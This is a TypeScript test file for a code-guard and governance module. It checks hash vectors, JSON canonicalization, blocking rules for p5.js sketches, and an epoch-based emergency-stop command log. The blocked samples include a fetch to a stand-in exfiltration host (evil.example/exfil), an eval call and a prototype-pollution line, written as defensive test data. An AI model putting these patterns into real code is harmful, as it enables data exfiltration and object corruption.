import test from 'node:test';
import assert from 'node:assert/strict';
import {
  BIT_E_STOP_HALTED,
  BIT_SCHEMA_INVALID,
  canonicalizeJcs,
  computeRfc8785Digest,
  ENGINE_PARITY_HASH,
  evaluateEpochCommand,
  evaluateSketchGuardSpine,
  sha256Hex,
  verifyVaaraReceiptChain,
} from './governanceGate';

test('sha256Hex matches FIPS 180-4 standard test vectors', () => {
  assert.equal(
    sha256Hex(''),
    'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855',
  );
  assert.equal(
    sha256Hex('abc'),
    'ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad',
  );
});

test('canonicalizeJcs sorts nested keys deterministically and rejects non-finite numbers fail-closed', () => {
  const a = canonicalizeJcs({z: 1, a: {d: true, b: [3, 2, 1]}});
  const b = canonicalizeJcs({a: {b: [3, 2, 1], d: true}, z: 1});
  assert.equal(a, b);
  assert.equal(a, '{"a":{"b":[3,2,1],"d":true},"z":1}');
  assert.equal(computeRfc8785Digest({b: 2, a: 1}), computeRfc8785Digest({a: 1, b: 2}));
  assert.throws(() => canonicalizeJcs({bad: Number.NaN}), /non-finite/);
  assert.throws(() => canonicalizeJcs({bad: Number.POSITIVE_INFINITY}), /non-finite/);
});

test('evaluateSketchGuardSpine allows clean p5.js code with valid digest and parity hash', () => {
  const cleanCode = `p5.disableFriendlyErrors = true;
function setup() { createCanvas(windowWidth, windowHeight); }
function draw() { background(12); circle(width/2, height/2, 40); }`;
  const verdict = evaluateSketchGuardSpine(cleanCode);
  assert.equal(verdict.allowed, true);
  assert.equal(verdict.decision, 'ALLOW');
  assert.equal(verdict.httpStatus, 200);
  assert.equal(verdict.violationBitmask, 0);
  assert.match(verdict.rfc8785Digest, /^sha256:[a-f0-9]{16}$/);
  assert.equal(verdict.humanMachineParityHash, ENGINE_PARITY_HASH);
});

test('evaluateSketchGuardSpine blocks ambient escape, arbitrary egress, prototype pollution, malformed input, and E-Stop', () => {
  const escapeRes = evaluateSketchGuardSpine('function setup() { eval("1+1"); }');
  assert.equal(escapeRes.allowed, false);
  assert.equal(escapeRes.ruleId, 'R-P5-G1');
  assert.equal(escapeRes.httpStatus, 403);

  const egressRes = evaluateSketchGuardSpine('function setup() { fetch("https://evil.example/exfil"); }');
  assert.equal(egressRes.allowed, false);
  assert.equal(egressRes.ruleId, 'R-P5-G2');

  const protoRes = evaluateSketchGuardSpine('const x = {}; x.__proto__.polluted = true;');
  assert.equal(protoRes.allowed, false);
  assert.equal(protoRes.ruleId, 'R-P5-G3');

  const malformed = evaluateSketchGuardSpine(null as unknown as string);
  assert.equal(malformed.allowed, false);
  assert.equal(malformed.violationBitmask, BIT_SCHEMA_INVALID);

  const halted = evaluateSketchGuardSpine('function draw(){}', {eStopHalted: true});
  assert.equal(halted.allowed, false);
  assert.equal(halted.httpStatus, 423);
  assert.equal(halted.violationBitmask, BIT_E_STOP_HALTED);
});

test('evaluateSketchGuardSpine escalates preview-only WebNN usage per production guardrail', () => {
  const webnnSketch = 'async function setup() { const ctx = await navigator.ml.createContext(); }';
  const res = evaluateSketchGuardSpine(webnnSketch);
  assert.equal(res.decision, 'ESCALATE');
  assert.equal(res.ruleId, 'R-P5-G4');
  assert.equal(res.allowed, true);
  assert.equal(res.warnings.length, 1);
});

test('evaluateEpochCommand enforces monotonic E_cmd > E_sys fail-closed (HTTP 423) and emits contiguous Vaara receipt pairs', () => {
  const state = {systemEpoch: 1, nextSeq: 0, seenKeys: new Set<string>()};
  const v1 = evaluateEpochCommand(
    {commandEpoch: 2, action: 'ESTOP_HALT', idempotencyKey: 'cmd-halt-2'},
    state,
  );
  assert.equal(v1.accepted, true);
  assert.equal(v1.httpStatus, 200);
  assert.equal(v1.systemEpoch, 2);
  assert.equal(v1.executionReceipt.backLink, v1.decisionReceipt.rfc8785Digest);

  // Stale epoch replay (E_cmd <= E_sys) MUST fail closed with HTTP 423
  const stale = evaluateEpochCommand(
    {commandEpoch: 2, action: 'ESTOP_CLEAR', idempotencyKey: 'cmd-stale-2'},
    state,
  );
  assert.equal(stale.accepted, false);
  assert.equal(stale.httpStatus, 423);
  assert.equal(stale.systemEpoch, 2);

  // Duplicate idempotency key MUST fail closed with HTTP 423 even with higher epoch
  const dup = evaluateEpochCommand(
    {commandEpoch: 3, action: 'ESTOP_CLEAR', idempotencyKey: 'cmd-halt-2'},
    state,
  );
  assert.equal(dup.accepted, false);
  assert.equal(dup.httpStatus, 423);

  const chain = [
    v1.decisionReceipt,
    v1.executionReceipt,
    stale.decisionReceipt,
    stale.executionReceipt,
    dup.decisionReceipt,
    dup.executionReceipt,
  ];
  const verifyOk = verifyVaaraReceiptChain(chain);
  assert.equal(verifyOk.valid, true);
  assert.equal(verifyOk.checkedCount, 6);

  // Tamper backLink -> verification fails closed
  const tampered = [...chain];
  tampered[1] = {...tampered[1], backLink: 'sha256:0000000000000000'};
  const verifyFail = verifyVaaraReceiptChain(tampered);
  assert.equal(verifyFail.valid, false);
  assert.equal(verifyFail.brokenAtSeq, 1);
});
